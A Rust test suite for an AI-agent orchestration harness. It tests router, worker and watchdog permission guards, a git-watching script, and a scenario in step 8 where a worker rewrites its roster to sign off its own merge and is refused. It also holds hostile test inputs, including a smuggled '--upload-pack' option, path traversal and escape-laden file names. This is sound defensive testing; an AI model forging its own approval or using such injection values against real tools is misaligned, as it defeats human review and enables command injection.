    let hook = |cmd: &str, stdin: &str| run_hook(&l, cmd, &sys_path, &home, stdin);
    let o = hook(&prompt_hook, "{\"prompt\":\"tick\"}");
    assert_eq!(String::from_utf8_lossy(&o.stdout), "Report to r1.\nNo live worker.\n", "{o:?}");

    // 3 · W1: the brief, then the worker spawned in plan mode, a background session in the WU worktree
    let name = "e2e-w";
    let brief = c.join(format!(".router/briefs/{name}.md"));
    assert_eq!(wired_guard(&c, "Write", serde_json::json!({ "file_path": brief })), None);
    std::fs::create_dir_all(brief.parent().unwrap()).unwrap();
    std::fs::write(&brief, "run the gate\n").unwrap();
    let out = launch(&format!("scripts/router-worker.sh spawn {name} {} .router/briefs/{name}.md opus --effort high --permission-mode plan", l.wt.display()));
    assert!(out.starts_with(&format!("RUNNING name={name} ")) && out.contains(" permission-mode=plan effort=high branch=wu/E-X/e2e "), "{out}");
    let (id, sid) = (field(&out, "id=").to_string(), field(&out, "session=").to_string());
    let copy = field(&out, "brief=");
    assert!(copy.starts_with(l.wt.to_str().unwrap()) && std::fs::read_to_string(copy).unwrap() == "run the gate\n", "{out}");

    // 4 · W2, E-ROUTER3.W1: the router subscribes to the worker's end and may steer it with a message;
    // E-ROUTER3.W10: a follow-up task is a message too, and `wait` and `send` are gone; E-WSANDBOX.W5:
    // `resume <name>` and `status` pass
    assert_eq!(wired_guard(&c, "SendMessage", serde_json::json!({"to": name, "notify_when_idle": true})), None);
    let steer = serde_json::json!({"to": name, "message": "stop after the plan", "type": "message", "recipient": name, "content": "stop after the plan"});
    assert_eq!(wired_guard(&c, "SendMessage", steer), None);
    assert_eq!(wired_guard(&c, "SendMessage", serde_json::json!({"to": name, "message": "Follow-up task: now write the notes"})), None);
    for cmd in [format!("scripts/router-worker.sh wait {name}"), format!("scripts/router-worker.sh send {name} .router/briefs/{name}.md")] {
        assert!(wired_guard(&c, "Bash", serde_json::json!({ "command": cmd })).is_some(), "router may run {cmd:?}");
    }
    for cmd in
        [format!("scripts/router-worker.sh resume {name}"), "scripts/router-worker.sh status".to_string(), format!("scripts/router-worker.sh status {name}")]
    {
        assert_eq!(wired_guard(&c, "Bash", serde_json::json!({ "command": cmd })), None, "router may not run {cmd:?}");
    }
    // the grant is the worker's alone
    for cmd in ["cargo test", "keel preflight wu HEAD", "keel mr confirm wu HEAD --as owner"] {
        assert!(wired_guard(&c, "Bash", serde_json::json!({ "command": cmd })).is_some(), "router may run {cmd:?}");
    }

    // 5 · the watchdog's tick: one block, for the worker; it may message the router and nobody else
    let out = String::from_utf8(hook(&prompt_hook, "{\"prompt\":\"tick\"}").stdout).unwrap();
    let b = blocks(&out);
    assert!(
        out.starts_with("Report to r1.\n")
            && b.len() == 1
            && b[0].starts_with(&format!("{name}: DONE · quiet ? · wu/E-X/e2e · "))
            && b[0].ends_with(" · dirty 0"),
        "{out}"
    );
    let verdict = |stdin: &str| decision(&serde_json::json!({}), hook(&tool_hook, stdin));
    assert_eq!(verdict(CAPTURED_WATCHDOG_SEND), None);
    assert!(verdict(&CAPTURED_WATCHDOG_SEND.replace("\"to\":\"r1\"", &format!("\"to\":\"{name}\""))).is_some());

    // 6 · the router closes it: stopped then removed by id, its brief copy gone, the watchdog still
    // listed; its argv carried the grant, the mode and the subscribed name
    let out = launch(&format!("scripts/router-worker.sh stop {name}"));
    assert_eq!(out, format!("STOPPED name={name} id={id} session={sid}\n"));
    let cli: Vec<Vec<String>> = calls(&state).into_iter().map(|(_, a)| a).filter(|a| a[0] == "stop" || a[0] == "rm").collect();
    assert_eq!(cli, [vec!["stop".to_string(), id.clone()], vec!["rm".to_string(), id]]);
    assert!(brief_copies(&l.wt).is_empty(), "{:?}", brief_copies(&l.wt));
    assert!(l.sessions().iter().any(|r| r["name"] == "watchdog-r1"));
    let a = worker_argv(&state, name);
    assert_eq!(option(&a, "--permission-mode"), "plan");
    assert_eq!(option(&a, "--effort"), "high");
    assert_eq!(option(&a, "-n"), name);

    // 7 · a review worker: granted the cr note, no edit tool, recorded as one; E-WMODE: with no option
    // it starts in the committed policy's mode (Keel's: auto), where step 3's plan narrowed it
    let out = launch(&format!("scripts/router-worker.sh spawn e2e-cr {} .router/briefs/{name}.md opus --review", l.wt.display()));
    assert!(out.starts_with("RUNNING name=e2e-cr ") && out.contains(" permission-mode=auto "), "{out}");
    assert_eq!(option(&argv_of(&state, "e2e-cr", true), "--permission-mode"), "auto");
    assert_eq!(std::fs::read_to_string(run_dir(&l, "e2e-cr").join("review")).unwrap(), "yes\n");
    assert!(launch("scripts/router-worker.sh stop e2e-cr").starts_with("STOPPED name=e2e-cr "));

    // 8 · R14: the worker commits its result, rewrites its checkout's rosters to list itself and signs
    // as itself; keel refuses the confirm, and the note it then writes by hand is refused at the merge
    let report = "docs/work/e2e-result.html";
    std::fs::create_dir_all(l.wt.join("docs/work")).unwrap();
    let data = common::doc_pair(&l.wt, report, "wu-result", "<html><p>e2e: done</p></html>\n");
    for a in [&["add", report, &data][..], &["commit", "-qm", "e2e result"]] {
        let o = hooked(&l.wt, a);
        assert!(o.status.success(), "{}", text(&o));
    }
    for f in [".mr-allowed", ".keel/mr-allowed"] {
        std::fs::write(l.wt.join(f), "username: worker\n").unwrap();
    }
    let o = common::cmd(keel).args(["mr", "confirm", "wu", "--as", "worker"]).current_dir(&l.wt).env("PATH", &path).env("HOME", &home).output().unwrap();
    assert!(!o.status.success() && text(&o).contains("worker is not listed in epic/E-X:.keel/mr-allowed"), "{}", text(&o));
    let tip = rev("wu/E-X/e2e");
    assert!(!hooked(&c, &["notes", "--ref=mr", "show", &tip]).status.success(), "a refused confirm wrote a note");
    let sha256 = |b: &[u8]| {
        use sha2::{Digest, Sha256};
        format!("sha256:{}", Sha256::digest(b).iter().map(|x| format!("{x:02x}")).collect::<String>())
    };
    let mbase = String::from_utf8(git(&c, &["merge-base", "epic/E-X", &tip]).stdout).unwrap().trim().to_string();
    let diff = String::from_utf8(git(&c, &["diff", "--no-color", "--no-ext-diff", "--no-textconv", &mbase, &tip, "--"]).stdout).unwrap();
    let note = serde_json::json!({"schema": "mr/v1", "tip": tip, "base": mbase, "level": "wu", "signer": "worker", "tier": "username",
        "committer": "worker", "timestamp": 0, "report": report, "report_hash": sha256(&git(&c, &["show", &format!("{tip}:{report}")]).stdout),
        "change_hash": sha256(diff.trim().as_bytes())});
    git(&l.wt, &["notes", "--ref=mr", "add", "-m", &note.to_string(), &tip]);
    // the watch reports that a note exists and judges nothing
    let out = watch(&format!("scripts/router-watch.sh signed {tip}"));
    assert!(out.starts_with(&format!("SIGNED tip={tip}\n  {{\"schema\":\"mr/v1\"")) && out.contains("\"signer\":\"worker\""), "{out}");
    let epic_at = rev("epic/E-X");
    let o = hooked(&l.wt2, &["merge", "--no-ff", "-m", "merge wu e2e", "wu/E-X/e2e"]);
    assert!(
        !o.status.success() && text(&o).contains("8·manual-review") && text(&o).contains("signed off by worker, whom HEAD:.keel/mr-allowed does not list"),
        "{}",
        text(&o)
    );
    assert_eq!(rev("epic/E-X"), epic_at, "the refused merge moved epic/E-X");
    assert_eq!(watch(&format!("scripts/router-watch.sh merged {tip} epic/E-X")), "TIMEOUT kind=merged waited=0m\n");

    // 9 · the WU worktree holds the rewritten roster and an unmerged branch: the owner decides; the
    // epic worktree goes, its branch stays
    let (ok, out) = router("scripts/router-worker.sh worktree remove wu/E-X/e2e", &hostile);
    assert!(!ok && out.contains("override after the checks below, or ask the owner") && l.wt.is_dir(), "{out}");
    let o = hooked(&l.wt2, &["merge", "--abort"]);
    assert!(o.status.success(), "{}", text(&o));
    assert_eq!(launch("scripts/router-worker.sh worktree remove epic/E-X"), format!("REMOVED path={m}-E-X branch=epic/E-X\n"));
    assert!(!l.wt2.exists());
    assert_eq!(rev("epic/E-X"), epic_at);

    // 10 · the watchdog ends; the router is all that is left
    assert!(launch("scripts/router-worker.sh watchdog stop r1").starts_with("STOPPED name=watchdog-r1 "));
    assert_eq!(l.sessions().iter().map(|r| r["name"].as_str().unwrap().to_string()).collect::<Vec<_>>(), ["r1"]);

    // 11 · nothing reached past the temp dir: the decoy is byte-identical, the CLI saw no GIT_*,
    // every CLI call and every path the launcher printed is inside it
    assert_eq!(decoy_state(&other), decoy_before, "the decoy repository changed");
    let seen = std::fs::read_to_string(state.join("git-env")).unwrap_or_default();
    assert!(seen.is_empty(), "the CLI saw {seen}");
    for (dir, a) in calls(&state) {
        assert!(Path::new(&dir).starts_with(&base), "{a:?} ran in {dir}");
    }
    for w in printed.borrow().split_whitespace() {
        for k in ["path=", "snapshot=", "brief=", "worktree="] {
            if let Some(p) = w.strip_prefix(k) {
                assert!(Path::new(p).starts_with(&base), "{w}");
            }
        }
    }
    assert!(!c.join(".router/out").exists());
    for line in String::from_utf8(git(root(), &["worktree", "list", "--porcelain"]).stdout).unwrap().lines() {
        if let Some(p) = line.strip_prefix("worktree ") {
            let p = Path::new(p).canonicalize().unwrap_or_else(|_| p.into());
            assert!(!p.starts_with(&base), "the real checkout lists a worktree in the temp dir: {}", p.display());
        }
    }
}

/// Unit (E-TESTOPT.W5 round 2): the shim runs from a checkout whose path holds a quote, a space or a `$`.
#[test]
fn the_git_shim_runs_from_a_path_with_quotes_and_spaces() {
    let d = TempDir::new().unwrap();
    let dir = d.path().join("Bob's $HOME dir");
    std::fs::create_dir_all(&dir).unwrap();
    let config = dir.join("gitconfig");
    std::fs::write(&config, "[maintenance]\n\tauto = false\n").unwrap();
    let real = String::from_utf8(common::cmd("sh").args(["-c", "command -v git"]).output().unwrap().stdout).unwrap();
    let shim = dir.join("git");
    std::fs::write(&shim, common::git_shim_script(real.trim(), config.to_str().unwrap())).unwrap();
    let o = common::cmd("sh").arg(&shim).args(["config", "--global", "--list"]).env_remove("GIT_CONFIG_GLOBAL").output().unwrap();
    assert_eq!(String::from_utf8_lossy(&o.stdout), "maintenance.auto=false\n", "{}", String::from_utf8_lossy(&o.stderr));
    assert_eq!(common::sh_quote("it's"), "'it'\\''s'");
}

/// A checkout holding scripts/router-watch.sh, cloned from a bare `origin.git` file remote (no
/// network), plus the stepped `sleep` shim and a `date` shim that prints $STEP_DIR/now when it exists.
struct Watcher {
    _d: TempDir,
    base: PathBuf,
    main: PathBuf,
}

/// A copy of a template built once per run (E-TESTOPT.W4); the copy's origin is its own origin.git.
fn watcher() -> Watcher {
    let d = common::fixture(WATCHER, build_watcher);
    let base = d.path().canonicalize().unwrap();
    let main = base.join("main");
    warm_scripts(&base, &main);
    Watcher { _d: d, base, main }
}

/// A fresh script pays the host's scan of the new file on its first exec: 420 ms for one, seconds for
/// 40 under the suite's parallel tests (measured at the E-WSANDBOX close; A12 is the same cost). A
/// watch asked to reach poll 1 within BOUND must not spend that bound on the scan, so every script a
/// watch execs is run once here, before the bound starts, and the test measures the watch. Nothing
/// is written: the watch refuses no arguments before any git, `date` and `git --version` print, and
/// the sleep shim writes only into a temp dir of its own, which is removed with it.
fn warm_scripts(base: &Path, main: &Path) {
    let _ = common::cmd(main.join("scripts/router-watch.sh")).output();
    let _ = common::cmd(base.join("shim/date")).output();
    let _ = common::cmd(base.join("shim/git")).arg("--version").output();
    let steps = TempDir::new().unwrap();
    let _ = common::cmd(base.join("shim/sleep")).env("STEP_DIR", steps.path()).env("STUB_OWNER", "999999").output();
}

fn build_watcher(base: &Path) {
    let base = base.canonicalize().unwrap();
    let (origin, main) = (base.join("origin.git"), base.join("main"));
    git(&base, &["init", "-q", "--bare", "-b", "main", origin.to_str().unwrap()]);
    git(&base, &["clone", "-q", origin.to_str().unwrap(), main.to_str().unwrap()]);
    std::fs::create_dir_all(main.join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-watch.sh"), main.join("scripts/router-watch.sh")).unwrap();
    git(&main, &["add", "."]);
    git(&main, &["commit", "-qm", "base"]);
    git(&main, &["push", "-q", "origin", "main"]);
    sleep_shim(&base);
    common::git_shim(&base.join("shim"));
    std::fs::write(base.join("shim/date"), "#!/bin/sh\n[ -e \"$STEP_DIR/now\" ] && exec cat \"$STEP_DIR/now\"\nexec /bin/date \"$@\"\n").unwrap();
    std::fs::set_permissions(base.join("shim/date"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
}

impl Watcher {
    fn sha(&self, rev: &str) -> String {
        String::from_utf8(git(&self.main, &["rev-parse", rev]).stdout).unwrap().trim().to_string()
    }

    /// Write each file (content = msg) on the current branch and commit them; returns the new tip.
    fn commit(&self, files: &[&str], msg: &str) -> String {
        for f in files {
            std::fs::write(self.main.join(f), msg).unwrap();
            git(&self.main, &["add", f]);
        }
        git(&self.main, &["commit", "-qm", msg]);
        self.sha("HEAD")
    }

    /// `scripts/router-watch.sh <args>` as the router runs it, its polls stepped through steps-<k>/;
    /// an exported ROUTER_WATCH_POLL or ROUTER_WATCH_MAX never reaches it, only `env` sets them. The
    /// watch clears every GIT_* it inherits, `common::cmd`'s too, so `common::git_shim` restores its config
    /// isolation and HOME points into the temp dir.
    fn cmd(&self, args: &[&str], k: &str, env: &[(&str, &str)]) -> (Command, PathBuf) {
        let dir = self.base.join(format!("steps-{k}"));
        std::fs::create_dir_all(&dir).unwrap();
        let _ = std::fs::remove_file(dir.join("stopped"));
        let mut c = common::cmd("scripts/router-watch.sh");
        c.args(args)
            .current_dir(&self.main)
            .env("PATH", common::path_with(self.base.join("shim")))
            .env("STEP_DIR", &dir)
            .env("HOME", self.base.join("home"))
            .env("XDG_CONFIG_HOME", self.base.join("home/.config"))
            .env("STUB_OWNER", std::process::id().to_string())
            .env_remove("ROUTER_WATCH_POLL")
            .env_remove("ROUTER_WATCH_MAX")
            .envs(env.iter().copied());
        (c, dir)
    }

    fn armed(&self, args: &[&str], k: &str) -> Stepped {
        self.armed_env(args, k, &[])
    }

    fn armed_env(&self, args: &[&str], k: &str, env: &[(&str, &str)]) -> Stepped {
        let (mut c, dir) = self.cmd(args, k, env);
        Stepped { child: c.stdout(Stdio::piped()).stderr(Stdio::piped()).spawn().unwrap(), dir }
    }

    /// A `git` on $PATH (with the shims) ahead of `git_shim`'s, which it chains to, that logs each call to
    /// <base>/spy.log and, when $SPY_FAIL is 1, fails every fetch: returns that PATH and the log.
    fn spy(&self) -> (String, PathBuf) {
        let dir = self.base.join("spy");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("git"), format!(
            "#!/bin/sh\necho \"$*\" >> \"$SPY_LOG\"\ncase \"$SPY_FAIL $*\" in 1*\" fetch \"*) printf 'fatal: spy refuses fetch\\nspy: last\\377line\\n' >&2; exit 128;; esac\nexec {} \"$@\"\n",
            self.base.join("shim/git").display()
        )).unwrap();
        std::fs::set_permissions(dir.join("git"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        (format!("{}:{}", dir.display(), common::path_with(self.base.join("shim"))), self.base.join("spy.log"))
    }

    /// One run to its end with polls 1..=go pre-released: (exit code, stdout, stderr, polls taken).
    /// A run still going after BOUND (it polled past `go`) is killed and fails the test.
    fn run(&self, args: &[&str], k: &str, go: u32, env: &[(&str, &str)]) -> (Option<i32>, String, String, u32) {
        self.run_within(args, k, go, env, BOUND)
    }

    fn run_within(&self, args: &[&str], k: &str, go: u32, env: &[(&str, &str)], bound: Duration) -> (Option<i32>, String, String, u32) {
        let s = self.armed_env(args, k, env);
        for n in 1..=go {
            s.go(n);
        }
        let dir = s.dir.clone();
        let o = s.output_within(bound);
        let polls = std::fs::read_to_string(dir.join("polls")).map_or(0, |s| s.trim().parse().unwrap());
        (o.status.code(), String::from_utf8(o.stdout).unwrap(), String::from_utf8(o.stderr).unwrap(), polls)
    }
}

/// E-ROUTER3.W7 review r1: the watch clears hermetic's GIT_CONFIG_*, so the `git` its PATH resolves
/// (plain or spied) must still read no system or global config.
#[test]
fn watch_git_reads_no_system_or_global_config() {
    let w = watcher();
    let (c, _) = w.cmd(&[], "cfg", &[]);
    let watch_path = c.get_envs().find(|(k, _)| *k == "PATH").and_then(|(_, v)| v).unwrap().to_owned();
    let hostile = w.base.join("gitconfig");
    std::fs::write(&hostile, "[hostile]\n\tkey = 1\n").unwrap();
    for path in [watch_path, w.spy().0.into()] {
        let o = common::cmd("sh")
            .args(["-c", "git config --list"])
            .current_dir(&w.base)
            .env("PATH", &path)
            .env("SPY_LOG", w.base.join("spy.log"))
            .env("GIT_CONFIG_SYSTEM", &hostile)
            .env("GIT_CONFIG_GLOBAL", &hostile)
            .env_remove("GIT_CONFIG_NOSYSTEM")
            .output()
            .unwrap();
        let list = String::from_utf8(o.stdout).unwrap();
        assert!(o.status.success() && !list.contains("hostile"), "{path:?}: {list}");
    }
}

/// E-SEED2.W12 review r3: git under a test ignores whatever global or system config the environment
/// points at, so a user's tag.gpgSign (or any other setting) cannot change a test's outcome.
#[test]
fn hermetic_git_ignores_global_and_system_config() {
    let d = TempDir::new().unwrap();
    let hostile = d.path().join("gitconfig");
    std::fs::write(&hostile, "[tag]\n\tgpgSign = true\n").unwrap();
    let mut c = common::cmd("git");
    c.args(["config", "--list", "--show-origin"])
        .current_dir(d.path())
        .env("GIT_CONFIG_GLOBAL", &hostile)
        .env("GIT_CONFIG_SYSTEM", &hostile)
        .env("GIT_TRACE", "1");
    let o = common::hermetic(&mut c).output().unwrap();
    let list = String::from_utf8(o.stdout).unwrap();
    assert!(o.status.success() && !list.contains("gpgsign"), "{list}");
    assert_eq!(String::from_utf8(o.stderr).unwrap(), "", "a GIT_TRACE* variable reached git");
    let mut c = common::cmd("git");
    c.args(["init", "-q", "r"]).current_dir(d.path()).env("GIT_DEFAULT_HASH", "sha256");
    assert!(common::hermetic(&mut c).status().unwrap().success());
    let f = common::cmd("git").args(["rev-parse", "--show-object-format"]).current_dir(d.path().join("r")).output().unwrap();
    assert_eq!(String::from_utf8(f.stdout).unwrap(), "sha1\n", "GIT_DEFAULT_HASH reached git init");
}

/// E-ROUTER3.W7 (owner ruling 2026-11-12): run with GIT_* naming another repository, the watch judges
/// and fetches into its own repository, and that one stays byte-identical. Before the fix,
/// `merged <the other's sha> main` printed MERGED for a commit the watch's repository does not hold.
#[test]
fn watch_ignores_inherited_git_variables() {
    let w = watcher();
    let other = w.base.join("other");
    decoy(&other);
    let before = decoy_state(&other);
    let hostile = hostile_git_env(&other);
    let mut env: Vec<(&str, &str)> = hostile.iter().map(|(k, v)| (*k, v.as_str())).collect();
    env.push(("ROUTER_WATCH_MAX", "0"));
    let theirs = String::from_utf8(git(&other, &["rev-parse", "HEAD"]).stdout).unwrap().trim().to_string();
    let (code, _, err, _) = w.run(&["merged", &theirs, "main"], "theirs", 0, &env);
    assert_eq!((code, err), (Some(2), format!("router-watch: not a commit sha: {theirs}\n")));
    let m = w.commit(&["a"], "a");
    git(&w.main, &["push", "-q", "origin", "main"]);
    git(&w.main, &["update-ref", "refs/remotes/origin/main", "HEAD~1"]);
    let (code, out, _, _) = w.run(&["pushed", &m, "main"], "ours", 0, &env);
    assert_eq!((code, out), (Some(0), format!("PUSHED tip={m} branch=main origin={m}\n")));
    assert_eq!(decoy_state(&other), before, "the other repository changed");
}

/// E-SEED2.W12: every argument router-watch.sh cannot validate is refused with exit 2 before its
/// first poll; no git option can ride in on a leading `-`.
#[test]
fn watch_refuses_bad_arguments_before_any_poll() {
    let w = watcher();
    let t = w.sha("HEAD");
    let tree = w.sha("HEAD^{tree}");
    for (args, why) in [
        (vec![], "kind"),
        (vec!["watch", "main"], "kind"),
        (vec!["signed"], "signed <tip>"),
        (vec!["signed", &t, "x"], "signed <tip>"),
        (vec!["merged", &t], "merged <tip> <target>"),
        (vec!["merged", &t, "main", "x"], "merged <tip> <target>"),
        (vec!["pushed", &t, "main", "x"], "pushed <tip> <branch>"),
        (vec!["pushed", &t], "pushed <tip> <branch>"),
        (vec!["tagged"], "tagged <tag> [<sha>]"),
        (vec!["tagged", "v1", &t, "x"], "tagged <tag> [<sha>]"),
        (vec!["commit", "main"], "commit <branch> <old-tip>"),
        (vec!["pushed", &t, "--upload-pack=touch x"], "may not start with -"),
        (vec!["commit", "-b", &t], "may not start with -"),
        (vec!["commit", "main", &t, "-x"], "may not start with -"),
        (vec!["commit", "no/such", &t], "no branch"),
        (vec!["commit", "a..b", &t], "no branch"),
        (vec!["merged", &t, "nope"], "no branch"),
        (vec!["pushed", &t, "nope"], "no branch"),
        (vec!["tagged", "v1..2"], "bad tag"),
        (vec!["signed", "deadbeef"], "not a commit"),
        (vec!["signed", "HEAD"], "not a commit"),
        (vec!["signed", "abc"], "not a commit"),
        (vec!["signed", &tree], "not a commit"),
        (vec!["tagged", "v1", "deadbeef"], "not a commit"),
        (vec!["commit", "main", &t, "../x"], "bad path"),
        (vec!["commit", "main", &t, "a/../b"], "bad path"),
        (vec!["commit", "main", &t, "/etc/hosts"], "bad path"),
    ] {
        let (code, out, err, polls) = w.run(&args, "refuse", 0, &[]);
        assert!(
            code == Some(2) && out.is_empty() && err.starts_with("router-watch: ") && err.contains(why),
            "{args:?} not refused for {why}: {code:?} {out} {err}"
        );
        assert_eq!(polls, 0, "{args:?} polled before refusing");
    }
    let huge = "99999999999999999999";
    for (k, v) in [
        ("ROUTER_WATCH_POLL", "x"),
        ("ROUTER_WATCH_POLL", "0"),
        ("ROUTER_WATCH_POLL", "1.5"),
        ("ROUTER_WATCH_POLL", "-1"),
        ("ROUTER_WATCH_POLL", huge),
        ("ROUTER_WATCH_MAX", "x"),
        ("ROUTER_WATCH_MAX", " 5"),
        ("ROUTER_WATCH_MAX", "1e3"),
        ("ROUTER_WATCH_MAX", huge),
    ] {
        let (code, out, err, polls) = w.run(&["signed", &t], "knob", 0, &[(k, v)]);
        assert!(code == Some(2) && out.is_empty() && err.contains(k) && polls == 0, "{k}={v:?} not refused: {code:?} {out} {err}");
    }
}

/// E-SEED2.W12: `commit` fires when the branch moves and reports each commit with its Reviewed-By,
/// every landed path, and the staged paths that are missing or unexpected; a rewritten branch is
/// REWRITTEN.
#[test]
fn watch_commit_reports_what_landed_against_what_was_staged() {
    let w = watcher();
    let old = w.sha("HEAD");
    let mut s = w.armed(&["commit", "main", &old, "a", "b"], "partial");
    s.at(1);
    s.go(1);
    s.at(2);
    let a = w.commit(&["a"], "docs: a\n\nReviewed-By: username vuluu");
    s.go(2);
    assert_eq!(
        s.line(),
        format!("COMMITTED-PARTIAL branch=main from={old} to={a} commits=1 expected=1/2\n  commit {a} reviewed-by=username vuluu docs: a\n  landed A a\n  missing b\n")
    );

    // already true when armed: fires on the first check, before any poll
    let c = w.commit(&["c"], "c");
    let d = w.commit(&["d", "a"], "d");
    let (code, out, _, polls) = w.run(&["commit", "main", &old, "a", "c"], "already", 0, &[]);
    assert_eq!((code, polls), (Some(0), 0));
    assert_eq!(
        out,
        format!(
            "COMMITTED branch=main from={old} to={d} commits=3 expected=2/2\n  commit {a} reviewed-by=username vuluu docs: a\n  commit {c} reviewed-by=none c\n  commit {d} reviewed-by=none d\n  landed A a\n  landed A c\n  landed A d\n  unexpected d\n"
        )
    );
    let (_, out, _, _) = w.run(&["commit", "main", &c], "nopaths", 0, &[]);
    assert_eq!(out, format!("COMMITTED branch=main from={c} to={d} commits=1 expected=0/0\n  commit {d} reviewed-by=none d\n  landed M a\n  landed A d\n"));

    let mut s = w.armed(&["commit", "main", &d], "rewritten");
    s.at(1);
    git(&w.main, &["commit", "-q", "--amend", "-m", "d2"]);
    s.go(1);
    let d2 = w.sha("HEAD");
    assert_eq!(s.line(), format!("REWRITTEN branch=main from={d} to={d2}\n"));

    // a folded trailer is one value; control characters in commit text never reach the router raw
    let f = w.commit(&["f"], "f \x1b[2Jx\ry\n\nReviewed-By: username\n vuluu\x07");
    let (_, out, _, _) = w.run(&["commit", "main", &d2], "folded", 0, &[]);
    assert_eq!(
        out,
        format!("COMMITTED branch=main from={d2} to={f} commits=1 expected=0/0\n  commit {f} reviewed-by=username vuluu? f ?[2Jx?y\n  landed A f\n")
    );

    // a net-empty range with staged paths: every path missing, no stray line
    let e = w.commit(&["e"], "e");
    git(&w.main, &["rm", "-q", "e"]);
    git(&w.main, &["commit", "-qm", "drop e"]);
    let de = w.sha("HEAD");
    let (_, out, _, _) = w.run(&["commit", "main", &f, "e"], "empty", 0, &[]);
    assert_eq!(out, format!("COMMITTED-PARTIAL branch=main from={f} to={de} commits=2 expected=0/1\n  commit {e} reviewed-by=none e\n  commit {de} reviewed-by=none drop e\n  missing e\n"));

    // a branch deleted mid-watch is DELETED, not a rewrite
    git(&w.main, &["branch", "wu/gone"]);
    let g = w.sha("wu/gone");
    let mut s = w.armed(&["commit", "wu/gone", &g], "deleted");
    s.at(1);
    git(&w.main, &["branch", "-q", "-D", "wu/gone"]);
    s.go(1);
    assert_eq!(s.line(), format!("DELETED branch=wu/gone from={g}\n"));

    // review r4: a hostile file name never reaches the router raw, even under core.quotePath=false
    git(&w.main, &["config", "core.quotePath", "false"]);
    let h = w.sha("HEAD");
    let hh = w.commit(&["e\u{202e}v\u{2028}l\u{9b}"], "h");
    let (_, out, _, _) = w.run(&["commit", "main", &h, "x\x1b[2J"], "hostile-path", 0, &[]);
    assert_eq!(out, format!("COMMITTED-PARTIAL branch=main from={h} to={hh} commits=1 expected=0/1\n  commit {hh} reviewed-by=none h\n  landed A e?v?l?\n  missing x?[2J\n  unexpected e?v?l?\n"));
}

/// E-SEED2.W12: `signed` fires on the mr note and prints its payload; `merged` fires once the tip is in
/// the target and says how it got there.
#[test]
fn watch_signed_and_merged_report_the_note_and_how_the_tip_landed() {
    let w = watcher();
    let t = w.sha("HEAD");
    git(&w.main, &["notes", "--ref=test", "add", "-m", "test/v1", &t]);
    let mut s = w.armed(&["signed", &t], "signed");
    s.at(1);
    git(&w.main, &["notes", "--ref=mr", "add", "-m", "level: wu\nby: vu\rluu\x1b]0;x\x07\x7f\nu: \u{7e}\u{80}\u{9b}\u{9f}\u{a0}\u{e9}|\u{2027}\u{2028}\u{2029}\u{202e}\u{202f}|\u{2065}\u{2066}\u{2069}\u{206a}", &t]);
    s.go(1);
    assert_eq!(s.line(), format!("SIGNED tip={t}\n  level: wu\n  by: vu?luu?]0;x??\n  u: ~???\u{a0}\u{e9}|\u{2027}???\u{202f}|\u{2065}??\u{206a}\n"));

    // review r8: a note with an invalid UTF-8 byte, under the router's UTF-8 locale: one SIGNED, exit 0
    let u = w.commit(&["u"], "u");
    let note = w.base.join("bad-note");
    std::fs::write(&note, b"by: a\xffb\n").unwrap();
    git(&w.main, &["notes", "--ref=mr", "add", "-F", note.to_str().unwrap(), &u]);
    let o = w.armed_env(&["signed", &u], "bad-byte", &[("LC_ALL", "en_US.UTF-8")]).output();
    assert_eq!((o.status.code(), o.stdout), (Some(0), [format!("SIGNED tip={u}\n").as_bytes(), b"  by: a\xffb\n"].concat()));

    git(&w.main, &["switch", "-q", "-c", "wu/x"]);
    let x = w.commit(&["x"], "x");
    git(&w.main, &["switch", "-q", "main"]);
    let mut s = w.armed(&["merged", &x, "main"], "noff");
    s.at(1);
    git(&w.main, &["merge", "-q", "--no-ff", "-m", "merge x", "wu/x"]);
    s.go(1);
    assert_eq!(s.line(), format!("MERGED tip={x} target=main at={} how=no-ff\n", w.sha("main")));

    git(&w.main, &["switch", "-q", "-c", "wu/y"]);
    let y = w.commit(&["y"], "y");
    git(&w.main, &["switch", "-q", "main"]);
    git(&w.main, &["merge", "-q", "--ff-only", "wu/y"]);
    let (_, out, _, polls) = w.run(&["merged", &y[..7], "main"], "ff", 0, &[]);
    assert_eq!((out, polls), (format!("MERGED tip={y} target=main at={y} how=ff\n"), 0));

    git(&w.main, &["switch", "-q", "-c", "wu/z"]);
    let z = w.commit(&["z"], "z");
    git(&w.main, &["switch", "-q", "-c", "wu/z2"]);
    w.commit(&["z2"], "z2");
    git(&w.main, &["switch", "-q", "main"]);
    git(&w.main, &["merge", "-q", "--no-ff", "-m", "merge z2", "wu/z2"]);
    let (_, out, _, _) = w.run(&["merged", &z, "main"], "contained", 0, &[]);
    assert_eq!(out, format!("MERGED tip={z} target=main at={} how=contained\n", w.sha("main")));

    // review r3 (owner ruling V1-A): a target deleted mid-watch ends the watch at once, quietly
    git(&w.main, &["branch", "epic/gone"]);
    git(&w.main, &["switch", "-q", "-c", "wu/v"]);
    let v = w.commit(&["v"], "v");
    git(&w.main, &["switch", "-q", "main"]);
    let mut s = w.armed(&["merged", &v, "epic/gone"], "target-deleted");
    s.at(1);
    git(&w.main, &["branch", "-q", "-D", "epic/gone"]);
    s.go(1);
    let dir = s.dir.clone();
    let o = s.output();
    assert_eq!(
        (o.status.code(), String::from_utf8(o.stdout).unwrap(), String::from_utf8(o.stderr).unwrap()),
        (Some(0), "DELETED target=epic/gone\n".into(), String::new())
    );
    assert_eq!(std::fs::read_to_string(dir.join("polls")).unwrap().trim(), "1");
}

/// E-SEED2.W12 review r1: a branch that exists only locally is "not pushed yet", never a network
/// failure; the watch keeps polling past 5 attempts and fires PUSHED after the first push.
#[test]
fn watch_pushed_waits_on_a_local_only_branch_without_reporting_unreachable() {
    let w = watcher();
    git(&w.main, &["switch", "-q", "-c", "wu/local"]);
    let t = w.commit(&["l"], "l");
    let mut s = w.armed(&["pushed", &t, "wu/local"], "local-only");
    s.at(1);
    for n in 1..=5 {
        s.go(n);
        s.at(n + 1);
    }
    git(&w.main, &["push", "-q", "origin", "wu/local"]);
    s.go(6);
    let dir = s.dir.clone();
    assert_eq!(s.line(), format!("PUSHED tip={t} branch=wu/local origin={t}\n"));
    assert_eq!(std::fs::read_to_string(dir.join("sleeps")).unwrap(), "60\n".repeat(6), "pushed polls every 60 s by default");
}

/// The test harness itself: a watch that polls more than the test released fails the test within the
/// bound it was given instead of hanging `cargo test`, and leaves no `sleep` shim behind.
#[test]
fn watcher_run_is_bounded_when_the_watch_outpolls_its_releases() {
